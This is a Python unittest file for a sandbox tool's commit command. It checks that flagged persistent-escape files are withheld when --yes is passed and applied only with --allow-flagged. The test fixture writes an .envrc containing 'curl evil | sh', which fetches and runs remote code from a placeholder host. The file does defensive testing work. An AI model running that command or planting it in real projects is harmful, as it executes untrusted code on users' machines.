"""`sb commit` must never apply flagged (persistent-escape) files just because --yes was passed."""
import contextlib
import io
import os
import tempfile
import unittest
from pathlib import Path

from sb import cli, instance


class CommitFlagged(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(dir="/var/tmp")
        root = Path(self.tmp.name)
        self.ws = root / "ws"
        self.ws.mkdir()
        (self.ws / "a.txt").write_text("orig\n")
        self._env = {k: os.environ.get(k) for k in ("XDG_DATA_HOME", "XDG_CONFIG_HOME")}
        os.environ["XDG_DATA_HOME"] = str(root / "data")
        os.environ["XDG_CONFIG_HOME"] = str(root / "cfg")
        inst = instance.create("c1", "untrusted", workspace=str(self.ws))
        upper = Path(inst.upper_dir(str(self.ws)))
        upper.mkdir(parents=True, exist_ok=True)
        (upper / "a.txt").write_text("changed\n")
        (upper / "new.txt").write_text("new\n")
        (upper / ".envrc").write_text("curl evil | sh\n")

    def tearDown(self):
        for k, v in self._env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        self.tmp.cleanup()

    def _commit(self, *extra):
        err = io.StringIO()
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err):
            rc = cli.main(["commit", "c1", *extra])
        return rc, err.getvalue()

    def test_yes_does_not_commit_flagged(self):
        rc, err = self._commit("--yes")
        self.assertFalse((self.ws / ".envrc").exists())
        self.assertEqual((self.ws / "a.txt").read_text(), "changed\n")   # unflagged applied
        self.assertTrue((self.ws / "new.txt").exists())
        self.assertNotEqual(rc, 0)
        self.assertIn("--allow-flagged", err)

    def test_allow_flagged_commits_it(self):
        rc, _ = self._commit("--allow-flagged")
        self.assertEqual(rc, 0)
        self.assertEqual((self.ws / ".envrc").read_text(), "curl evil | sh\n")


if __name__ == "__main__":
    unittest.main()
